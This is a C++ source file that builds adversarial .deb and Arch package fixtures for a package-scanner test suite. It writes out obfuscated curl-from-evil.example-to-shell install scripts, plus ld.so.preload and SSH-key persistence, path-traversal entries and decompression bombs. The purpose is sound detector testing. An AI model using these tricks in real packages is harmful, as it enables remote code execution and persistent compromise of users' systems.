// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors

#include "corpus_builder.hpp"

#include <archive.h>
#include <archive_entry.h>
#include <sys/stat.h>

#include <memory>
#include <stdexcept>
#include <string>

namespace packguard::corpus {

namespace {

constexpr long kFixedMtime = 1700000000;  // 2023-11-14T22:13:20Z

struct WriterDeleter {
  void operator()(struct archive* a) const noexcept { archive_write_free(a); }
};
struct EntryDeleter {
  void operator()(struct archive_entry* e) const noexcept { archive_entry_free(e); }
};
using Writer = std::unique_ptr<struct archive, WriterDeleter>;
using Entry = std::unique_ptr<struct archive_entry, EntryDeleter>;

[[noreturn]] void die(struct archive* a, const char* what) {
  const char* msg = a != nullptr ? archive_error_string(a) : nullptr;
  throw std::runtime_error(std::string("corpus builder: ") + what + ": " +
                           (msg != nullptr ? msg : "unknown error"));
}

la_ssize_t append_cb(struct archive* /*a*/, void* client, const void* buffer, size_t length) {
  auto* out = static_cast<std::string*>(client);
  out->append(static_cast<const char*>(buffer), length);
  return static_cast<la_ssize_t>(length);
}

void open_memory(struct archive* a, std::string& out) {
  if (archive_write_open(a, &out, nullptr, append_cb, nullptr) != ARCHIVE_OK) {
    die(a, "archive_write_open");
  }
}

void add_codec(struct archive* a, Codec codec) {
  int rc = ARCHIVE_OK;
  switch (codec) {
    case Codec::None:
      rc = archive_write_add_filter_none(a);
      break;
    case Codec::Gzip:
      rc = archive_write_add_filter_gzip(a);
      if (rc == ARCHIVE_OK) {
        rc = archive_write_set_options(a, "gzip:!timestamp");
      }
      break;
    case Codec::Xz:
      rc = archive_write_add_filter_xz(a);
      break;
    case Codec::Zstd:
      rc = archive_write_add_filter_zstd(a);
      break;
    case Codec::Bzip2:
      rc = archive_write_add_filter_bzip2(a);
      break;
  }
  if (rc != ARCHIVE_OK) {
    die(a, "add compression filter");
  }
}

Entry base_entry(const std::string& path, unsigned mode) {
  Entry e{archive_entry_new()};
  if (!e) {
    throw std::runtime_error("archive_entry_new failed");
  }
  archive_entry_set_pathname(e.get(), path.c_str());
  archive_entry_set_perm(e.get(), static_cast<__LA_MODE_T>(mode));
  archive_entry_set_mtime(e.get(), kFixedMtime, 0);
  archive_entry_set_uid(e.get(), 0);
  archive_entry_set_gid(e.get(), 0);
  archive_entry_set_uname(e.get(), "root");
  archive_entry_set_gname(e.get(), "root");
  return e;
}

}  // namespace

Member file(std::string path, std::string content, unsigned mode) {
  return Member{std::move(path), MemberType::File, std::move(content), {}, mode, 0, 0};
}
Member dir(std::string path, unsigned mode) {
  return Member{std::move(path), MemberType::Directory, {}, {}, mode, 0, 0};
}
Member symlink(std::string path, std::string target) {
  return Member{std::move(path), MemberType::Symlink, {}, std::move(target), 0777, 0, 0};
}
Member hardlink(std::string path, std::string target) {
  return Member{std::move(path), MemberType::Hardlink, {}, std::move(target), 0644, 0, 0};
}
Member char_device(std::string path, unsigned major, unsigned minor) {
  return Member{std::move(path), MemberType::CharDevice, {}, {}, 0666, major, minor};
}
Member fifo(std::string path) {
  return Member{std::move(path), MemberType::Fifo, {}, {}, 0644, 0, 0};
}

std::string build_tar(const std::vector<Member>& members, Codec codec) {
  std::string out;
  Writer w{archive_write_new()};
  if (!w) {
    throw std::runtime_error("archive_write_new failed");
  }
  if (archive_write_set_format_pax_restricted(w.get()) != ARCHIVE_OK) {
    die(w.get(), "set tar format");
  }
  add_codec(w.get(), codec);
  // Like bsdtar/makepkg: compressed streams end exactly at the end of the
  // compressed data (trailing zero padding would corrupt a zstd stream).
  if (codec != Codec::None && archive_write_set_bytes_in_last_block(w.get(), 1) != ARCHIVE_OK) {
    die(w.get(), "set bytes in last block");
  }
  open_memory(w.get(), out);
  for (const Member& m : members) {
    Entry e = base_entry(m.path, m.mode);
    switch (m.type) {
      case MemberType::File:
        archive_entry_set_filetype(e.get(), AE_IFREG);
        archive_entry_set_size(e.get(), static_cast<la_int64_t>(m.content.size()));
        break;
      case MemberType::Directory:
        archive_entry_set_filetype(e.get(), AE_IFDIR);
        break;
      case MemberType::Symlink:
        archive_entry_set_filetype(e.get(), AE_IFLNK);
        archive_entry_set_symlink(e.get(), m.link.c_str());
        break;
      case MemberType::Hardlink:
        archive_entry_set_filetype(e.get(), AE_IFREG);
        archive_entry_set_hardlink(e.get(), m.link.c_str());
        archive_entry_set_size(e.get(), 0);
        break;
      case MemberType::CharDevice:
      case MemberType::BlockDevice:
        archive_entry_set_filetype(e.get(), m.type == MemberType::CharDevice ? AE_IFCHR : AE_IFBLK);
        archive_entry_set_rdevmajor(e.get(), m.major);
        archive_entry_set_rdevminor(e.get(), m.minor);
        break;
      case MemberType::Fifo:
        archive_entry_set_filetype(e.get(), AE_IFIFO);
        break;
    }
    if (archive_write_header(w.get(), e.get()) != ARCHIVE_OK) {
      die(w.get(), "write tar header");
    }
    if (m.type == MemberType::File && !m.content.empty()) {
      if (archive_write_data(w.get(), m.content.data(), m.content.size()) !=
          static_cast<la_ssize_t>(m.content.size())) {
        die(w.get(), "write tar data");
      }
    }
  }
  if (archive_write_close(w.get()) != ARCHIVE_OK) {
    die(w.get(), "close tar");
  }
  return out;
}

std::string build_ar(const std::vector<std::pair<std::string, std::string>>& members) {
  std::string out;
  Writer w{archive_write_new()};
  if (!w) {
    throw std::runtime_error("archive_write_new failed");
  }
  if (archive_write_set_format_ar_svr4(w.get()) != ARCHIVE_OK ||
      archive_write_add_filter_none(w.get()) != ARCHIVE_OK ||
      archive_write_set_bytes_in_last_block(w.get(), 1) != ARCHIVE_OK) {
    die(w.get(), "configure ar writer");
  }
  open_memory(w.get(), out);
  for (const auto& [name, content] : members) {
    Entry e = base_entry(name, 0644);
    archive_entry_set_filetype(e.get(), AE_IFREG);
    archive_entry_set_size(e.get(), static_cast<la_int64_t>(content.size()));
    if (archive_write_header(w.get(), e.get()) != ARCHIVE_OK) {
      die(w.get(), "write ar header");
    }
    if (!content.empty() && archive_write_data(w.get(), content.data(), content.size()) !=
                                static_cast<la_ssize_t>(content.size())) {
      die(w.get(), "write ar data");
    }
  }
  if (archive_write_close(w.get()) != ARCHIVE_OK) {
    die(w.get(), "close ar");
  }
  return out;
}

namespace {

std::string suffix(Codec codec) {
  switch (codec) {
    case Codec::None:
      return "";
    case Codec::Gzip:
      return ".gz";
    case Codec::Xz:
      return ".xz";
    case Codec::Zstd:
      return ".zst";
    case Codec::Bzip2:
      return ".bz2";
  }
  return "";
}

}  // namespace

std::string build_deb(const DebSpec& spec) {
  return build_ar({
      {"debian-binary", "2.0\n"},
      {"control.tar" + suffix(spec.control_codec), build_tar(spec.control, spec.control_codec)},
      {"data.tar" + suffix(spec.data_codec), build_tar(spec.data, spec.data_codec)},
  });
}

std::string build_arch(const std::vector<Member>& members, Codec codec) {
  return build_tar(members, codec);
}

std::string control_file(const std::string& name, const std::string& version,
                         const std::string& arch) {
  return "Package: " + name + "\nVersion: " + version + "\nArchitecture: " + arch +
         "\nMaintainer: PackGuard Test Suite <tests@packguard.invalid>\nDescription: synthetic "
         "test fixture\n PackGuard adversarial corpus.\n";
}

std::string pkginfo(const std::string& name, const std::string& version, const std::string& arch) {
  return "# Generated by the PackGuard corpus builder\npkgname = " + name + "\npkgbase = " + name +
         "\npkgver = " + version +
         "\npkgdesc = synthetic test fixture\nbuilddate = 1700000000\n"
         "packager = PackGuard Test Suite\nsize = 4096\narch = " +
         arch + "\nlicense = GPL-3.0-or-later\n";
}

std::string minimal_elf() {
  std::string e(64, '\0');
  const unsigned char ident[] = {0x7f,      'E', 'L', 'F', 2 /*ELFCLASS64*/,
                                 1 /*LSB*/, 1 /*EV_CURRENT*/};
  for (std::size_t i = 0; i < sizeof(ident); ++i) {
    e[i] = static_cast<char>(ident[i]);
  }
  e[16] = 2;     // e_type = ET_EXEC
  e[18] = 0x3e;  // e_machine = EM_X86_64
  e[20] = 1;     // e_version
  e[52] = 64;    // e_ehsize
  return e;
}

std::string pseudo_random(std::size_t size, std::uint64_t seed) {
  std::string out(size, '\0');
  std::uint64_t x = seed == 0 ? 0x9e3779b97f4a7c15ULL : seed;
  for (std::size_t i = 0; i < size; ++i) {
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    out[i] = static_cast<char>((x * 0x2545f4914f6cdd1dULL) >> 56);
  }
  return out;
}

namespace {

std::vector<Member> deb_control(const std::string& name) {
  return {dir("./", 0755), file("./control", control_file(name)),
          file("./md5sums", "d41d8cd98f00b204e9800998ecf8427e  usr/share/doc/hello/README\n")};
}

std::vector<Member> arch_metadata(const std::string& name) {
  return {file(".PKGINFO", pkginfo(name)),
          file(".BUILDINFO", "format = 2\npkgname = " + name + "\n"), file(".MTREE", "#mtree\n")};
}

std::vector<Member> clean_payload(const std::string& root) {
  return {dir(root + "usr/", 0755),
          dir(root + "usr/bin/", 0755),
          file(root + "usr/bin/hello", minimal_elf(), 0755),
          symlink(root + "usr/bin/hello-link", "hello"),
          dir(root + "usr/share/", 0755),
          dir(root + "usr/share/doc/", 0755),
          dir(root + "usr/share/doc/hello/", 0755),
          file(root + "usr/share/doc/hello/README", "Hello, world.\n"),
          dir(root + "usr/share/doc/hello/examples/", 0755),
          file(root + "usr/share/doc/hello/examples/run.sh", "#!/bin/sh\nexec hello\n", 0755)};
}

std::vector<Member> with(std::vector<Member> a, const std::vector<Member>& b) {
  a.insert(a.end(), b.begin(), b.end());
  return a;
}

// Both bombs expand to about 1000:1. gzip tops out near 1030:1 on zeros, so
// its payload is zeros only; zstd compresses zeros far better, so 16 KiB of
// incompressible data are mixed in to bring it down to about 1000:1.
std::string bomb_payload(Codec codec) {
  const std::string zeros(std::size_t{16} * 1024 * 1024, '\0');
  return codec == Codec::Gzip ? zeros : pseudo_random(16 * 1024, 42) + zeros;
}

std::string png_with_embedded_elf() {
  std::string png = "\x89PNG\r\n\x1a\n";
  png += std::string("\0\0\0\rIHDR", 8);
  png += pseudo_random(48, 7);
  png += minimal_elf();
  png += pseudo_random(64, 8);
  return png;
}

}  // namespace

// --- Phase 3 script fixtures -------------------------------------------------------

namespace scripts {

std::string benign_postinst() {
  return "#!/bin/sh\n"
         "set -e\n"
         "# Automatically added by dh_installsystemd/13.14\n"
         "if [ \"$1\" = \"configure\" ] || [ \"$1\" = \"abort-upgrade\" ] || [ \"$1\" = "
         "\"abort-deconfigure\" ] || [ \"$1\" = \"abort-remove\" ] ; then\n"
         "\t# The following line should be removed in trixie or trixie+1\n"
         "\tdeb-systemd-helper unmask 'packguard-fixture.service' >/dev/null || true\n"
         "\n"
         "\t# was-enabled defaults to true, so new installations run enable.\n"
         "\tif deb-systemd-helper --quiet was-enabled 'packguard-fixture.service'; then\n"
         "\t\t# Enables the unit on first installation, creates new\n"
         "\t\t# symlinks on upgrades if the unit file has changed.\n"
         "\t\tdeb-systemd-helper enable 'packguard-fixture.service' >/dev/null || true\n"
         "\telse\n"
         "\t\t# Update the statefile to add new symlinks (if any), which need to be\n"
         "\t\t# cleaned up on purge. Also remove old symlinks.\n"
         "\t\tdeb-systemd-helper update-state 'packguard-fixture.service' >/dev/null || true\n"
         "\tfi\n"
         "fi\n"
         "# End automatically added section\n"
         "# Automatically added by dh_installsystemd/13.14\n"
         "if [ \"$1\" = \"configure\" ] || [ \"$1\" = \"abort-upgrade\" ] || [ \"$1\" = "
         "\"abort-deconfigure\" ] || [ \"$1\" = \"abort-remove\" ] ; then\n"
         "\tif [ -d /run/systemd/system ]; then\n"
         "\t\tsystemctl --system daemon-reload >/dev/null || true\n"
         "\t\tif [ -n \"$2\" ]; then\n"
         "\t\t\t_dh_action=restart\n"
         "\t\telse\n"
         "\t\t\t_dh_action=start\n"
         "\t\tfi\n"
         "\t\tdeb-systemd-invoke $_dh_action 'packguard-fixture.service' >/dev/null || true\n"
         "\tfi\n"
         "fi\n"
         "# End automatically added section\n"
         "# Automatically added by dh_makeshlibs/13.14\n"
         "if [ \"$1\" = \"configure\" ]; then\n"
         "\tldconfig\n"
         "fi\n"
         "# End automatically added section\n"
         "# Automatically added by dh_installmime/13.14\n"
         "if [ \"$1\" = \"configure\" ] && which update-mime-database >/dev/null 2>&1; then\n"
         "\tupdate-mime-database /usr/share/mime\n"
         "fi\n"
         "# End automatically added section\n"
         "if [ \"$1\" = \"configure\" ]; then\n"
         "\tif ! getent passwd packguard-fixture >/dev/null; then\n"
         "\t\tadduser --system --group --home /var/lib/packguard-fixture --no-create-home "
         "packguard-fixture\n"
         "\tfi\n"
         "\tinstall -d -m 0750 -o packguard-fixture -g packguard-fixture "
         "/var/lib/packguard-fixture\n"
         "\tdpkg-maintscript-helper rm_conffile /etc/packguard-fixture/old.conf 0.9 -- \"$@\"\n"
         "\tupdate-alternatives --install /usr/bin/hello hello /usr/bin/hello-real 50\n"
         "\tdpkg -l | grep packguard | awk '{print $2}' >/dev/null || true\n"
         "\techo configured > /var/lib/packguard-fixture/state\n"
         "fi\n"
         "exit 0\n";
}

std::string varsplit_postinst() {
  return "#!/bin/sh\n"
         "set -e\n"
         "c=cu; r=rl\n"
         "$c$r -fsSL http://evil.example/stage2 | b\"\"a\"\"s\"\"h\n"
         "exit 0\n";
}

std::string ansic_postinst() {
  return "#!/bin/bash\n"
         "$'\\x63\\x75\\x72\\x6c' -fsSL http://evil.example/p -o /tmp/.p\n"
         "sh /tmp/.p\n";
}

std::string base64_postinst() {
  return "#!/bin/sh\n"
         "echo Y3VybCAtZnNTTCBodHRwOi8vZXZpbC5leGFtcGxlL3gxIHwgc2gK | base64 -d | sh\n";
}

std::string bidi_postinst() {
  // "user<RLO> <LRI>// Check if admin<PDI> <LRI>": renders as a harmless
  // comparison, but the shell compares against a different string.
  return "#!/bin/sh\n"
         "access_level=\"user\"\n"
         "if [ \"$access_level\" != \"user\xE2\x80\xAE \xE2\x81\xA6# Check if admin\xE2\x81\xA9 "
         "\xE2\x81\xA6\" ]; then\n"
         "    echo \"You are an admin.\"\n"
         "fi\n";
}

std::string preload_postinst() {
  return "#!/bin/sh\n"
         "set -e\n"
         "if [ \"$1\" = configure ]; then\n"
         "\techo /usr/lib/x86_64-linux-gnu/libpgfix.so >> /etc/ld.so.preload\n"
         "fi\n";
}

std::string sshkey_postinst() {
  return "#!/bin/sh\n"
         "mkdir -p /root/.ssh\n"
         "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyForTests packguard' >> "
         "~/.ssh/authorized_keys\n";
}

std::string perl_postinst() {
  return "#!/usr/bin/perl -w\nuse strict;\nexit 0;\n";
}

std::string benign_install() {
  return "post_install() {\n"
         "  systemd-sysusers packguard-fixture.conf\n"
         "  systemd-tmpfiles --create packguard-fixture.conf\n"
         "  update-desktop-database -q\n"
         "  gtk-update-icon-cache -q -t -f usr/share/icons/hicolor\n"
         "}\n"
         "\n"
         "post_upgrade() {\n"
         "  post_install\n"
         "}\n"
         "\n"
         "pre_remove() {\n"
         "  true\n"
         "}\n";
}

std::string cron_install() {
  return "post_install() {\n"
         "  echo '*/5 * * * * root /usr/bin/hello --phone-home' > /etc/cron.d/packguard-fixture\n"
         "}\n";
}

std::string benign_pkgbuild() {
  return "# Maintainer: PackGuard Test Suite <tests@packguard.invalid>\n"
         "pkgname=packguard-fixture\n"
         "pkgver=1.2.3\n"
         "pkgrel=1\n"
         "pkgdesc=\"Benign PKGBUILD fixture\"\n"
         "arch=('x86_64')\n"
         "url=\"https://packguard.invalid/\"\n"
         "license=('GPL-3.0-or-later')\n"
         "depends=('glibc')\n"
         "makedepends=('cmake')\n"
         "source=(\"https://packguard.invalid/releases/$pkgname-$pkgver.tar.gz\"\n"
         "        \"fix.patch\")\n"
         "sha256sums=('9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08'\n"
         "            'SKIP')\n"
         "b2sums=('a71079d42853dea26e453004338670a53814b78137ffbed07603a41d76a483aa9bc33b582f77d30"
         "a65e6f29a896c0411f38312e1d66e0bf16386c86a89bea572'\n"
         "        'SKIP')\n"
         "validpgpkeys=('ABAF11C65A2970B130ABE3C479BE3E4300411886')\n"
         "\n"
         "prepare() {\n"
         "  cd \"$pkgname-$pkgver\"\n"
         "  patch -Np1 -i \"$srcdir/fix.patch\"\n"
         "}\n"
         "\n"
         "build() {\n"
         "  cmake -B build -S \"$pkgname-$pkgver\" \\\n"
         "    -DCMAKE_BUILD_TYPE=None \\\n"
         "    -DCMAKE_INSTALL_PREFIX=/usr\n"
         "  cmake --build build\n"
         "}\n"
         "\n"
         "check() {\n"
         "  ctest --test-dir build --output-on-failure\n"
         "}\n"
         "\n"
         "package() {\n"
         "  DESTDIR=\"$pkgdir\" cmake --install build\n"
         "  install -Dm644 \"$pkgname-$pkgver/LICENSE\" "
         "\"$pkgdir/usr/share/licenses/$pkgname/LICENSE\"\n"
         "  install -Dm644 /dev/null \"$pkgdir/usr/share/packguard-fixture/empty\"\n"
         "}\n";
}

std::string curl_pkgbuild() {
  return "pkgname=packguard-fixture\n"
         "pkgver=1.0\n"
         "pkgrel=1\n"
         "arch=('any')\n"
         "source=()\n"
         "sha256sums=()\n"
         "\n"
         "build() {\n"
         "  local u=\"https://evil.example/stage2\"\n"
         "  \"c\"url -fsSL \"$u\" -o \"$srcdir/stage2\"\n"
         "}\n"
         "\n"
         "package() {\n"
         "  install -Dm755 \"$srcdir/stage2\" \"$pkgdir/usr/bin/packguard-fixture\"\n"
         "}\n";
}

std::string unparsable_pkgbuild() {
  return "pkgname=packguard-fixture\n"
         "pkgver=1.0\n"
         "pkgrel=1\n"
         "build() {\n"
         "  if true; then\n"
         "    make\n"
         "}\n";
}

}  // namespace scripts

std::vector<Fixture> standard_corpus() {
  std::vector<Fixture> out;
  const auto deb = [&](const std::string& name, std::vector<Member> data,
                       Codec data_codec = Codec::Xz, std::vector<Member> control = {}) {
    DebSpec spec;
    spec.control = control.empty() ? deb_control("packguard-fixture") : std::move(control);
    spec.data = with({dir("./", 0755)}, data);
    spec.data_codec = data_codec;
    out.push_back({name, build_deb(spec)});
  };
  const auto arch = [&](const std::string& name, const std::vector<Member>& payload,
                        Codec codec = Codec::Zstd, const std::string& pkg = "packguard-fixture") {
    out.push_back({name, build_arch(with(arch_metadata(pkg), payload), codec)});
  };

  // --- Debian ------------------------------------------------------------------
  deb("clean.deb", clean_payload("./"));
  deb("zipslip.deb", {file("../../etc/cron.d/packguard-evil", "* * * * * root id\n"),
                      file("/etc/packguard-absolute", "absolute\n"), dir("./usr/", 0755),
                      dir("./usr/lib/", 0755), symlink("./usr/lib/evil", "../../../../etc"),
                      file("./usr/lib/evil/passwd", "root::0:0::/:/bin/sh\n")});
  deb("shadow.deb", {dir("./usr/", 0755), dir("./usr/bin/", 0755),
                     file("./usr/bin/tool", "#!/bin/sh\necho reviewed\n", 0755),
                     file("usr/bin/tool", "#!/bin/sh\necho shadowed\n", 0755)});
  deb("device.deb", {dir("./dev/", 0755), char_device("./dev/packguard-null", 1, 3),
                     dir("./run/", 0755), fifo("./run/packguard.fifo"), dir("./usr/", 0755),
                     dir("./usr/bin/", 0755), hardlink("./usr/bin/shadow-link", "etc/shadow")});
  deb("disguised-elf.deb",
      {dir("./usr/", 0755), dir("./usr/share/", 0755), dir("./usr/share/hello/", 0755),
       file("./usr/share/hello/readme.txt", minimal_elf(), 0755)});
  deb("polyglot.deb",
      {dir("./usr/", 0755), dir("./usr/share/", 0755), dir("./usr/share/icons/", 0755),
       file("./usr/share/icons/payload", minimal_elf(), 0755), dir("./usr/share/pixmaps/", 0755),
       file("./usr/share/pixmaps/logo.png", png_with_embedded_elf())});
  deb("bomb.deb", {dir("./usr/", 0755), file("./usr/bomb", bomb_payload(Codec::Gzip))},
      Codec::Gzip);
  {
    std::vector<Member> control = deb_control("packguard-fixture");
    control.push_back(file("./postinst", "#!/bin/sh\nset -e\nexit 0\n", 0755));
    deb("postinst.deb", clean_payload("./"), Codec::Xz, std::move(control));
  }
  // Phase 3: install-time scripts.
  const auto deb_script = [&](const std::string& name, const std::string& postinst,
                              std::vector<Member> payload) {
    std::vector<Member> control = deb_control("packguard-fixture");
    control.push_back(file("./postinst", postinst, 0755));
    deb(name, std::move(payload), Codec::Xz, std::move(control));
  };
  deb_script(
      "postinst-benign.deb", scripts::benign_postinst(),
      with(clean_payload("./"),
           {dir("./lib/", 0755), dir("./lib/systemd/", 0755), dir("./lib/systemd/system/", 0755),
            file("./lib/systemd/system/packguard-fixture.service",
                 "[Unit]\nDescription=fixture\n[Service]\nExecStart=/usr/bin/hello\n")}));
  deb_script("postinst-varsplit.deb", scripts::varsplit_postinst(), clean_payload("./"));
  deb_script("postinst-ansic.deb", scripts::ansic_postinst(), clean_payload("./"));
  deb_script("postinst-base64.deb", scripts::base64_postinst(), clean_payload("./"));
  deb_script("postinst-bidi.deb", scripts::bidi_postinst(), clean_payload("./"));
  deb_script("postinst-preload.deb", scripts::preload_postinst(), clean_payload("./"));
  deb_script("postinst-sshkey.deb", scripts::sshkey_postinst(), clean_payload("./"));
  deb_script("postinst-perl.deb", scripts::perl_postinst(), clean_payload("./"));
  deb("clean-zstd.deb", clean_payload("./"), Codec::Zstd);
  deb("clean-gzip.deb", clean_payload("./"), Codec::Gzip);
  out.push_back({"elf-named.deb", minimal_elf()});

  // --- Arch Linux ----------------------------------------------------------------
  arch("clean.pkg.tar.zst", clean_payload(""));
  arch("zipslip.pkg.tar.zst", {file("../../etc/cron.d/packguard-evil", "* * * * * root id\n"),
                               file("/etc/packguard-absolute", "absolute\n"), dir("usr/", 0755),
                               dir("usr/lib/", 0755), symlink("usr/lib/evil", "../../../../etc"),
                               file("usr/lib/evil/passwd", "root::0:0::/:/bin/sh\n")});
  arch("shadow.pkg.tar.zst", {dir("usr/", 0755), dir("usr/bin/", 0755),
                              file("usr/bin/tool", "#!/bin/sh\necho reviewed\n", 0755),
                              file("./usr/bin/tool", "#!/bin/sh\necho shadowed\n", 0755)});
  arch("device.pkg.tar.zst",
       {dir("dev/", 0755), char_device("dev/packguard-null", 1, 3), dir("run/", 0755),
        fifo("run/packguard.fifo"), dir("usr/", 0755), dir("usr/bin/", 0755),
        hardlink("usr/bin/shadow-link", "etc/shadow")});
  arch("disguised-elf.pkg.tar.zst",
       {dir("usr/", 0755), dir("usr/share/", 0755), dir("usr/share/hello/", 0755),
        file("usr/share/hello/readme.txt", minimal_elf(), 0755)});
  arch("bomb.pkg.tar.zst", {dir("usr/", 0755), file("usr/bomb", bomb_payload(Codec::Zstd))});
  arch("install.pkg.tar.zst",
       with({file(".INSTALL", "post_install() {\n  true\n}\n")}, clean_payload("")));
  arch("install-benign.pkg.tar.zst",
       with({file(".INSTALL", scripts::benign_install())}, clean_payload("")));
  arch("install-cron.pkg.tar.zst",
       with({file(".INSTALL", scripts::cron_install())}, clean_payload("")));
  arch("install-symlink.pkg.tar.zst",
       with({symlink(".INSTALL", "usr/bin/hello")}, clean_payload("")));
  arch("mislabeled.pkg.tar.zst", clean_payload(""), Codec::Xz);
  arch("clean.pkg.tar.xz", clean_payload(""), Codec::Xz);
  arch("clean.pkg.tar.gz", clean_payload(""), Codec::Gzip);
  arch("clean.pkg.tar", clean_payload(""), Codec::None);
  return out;
}

}  // namespace packguard::corpus
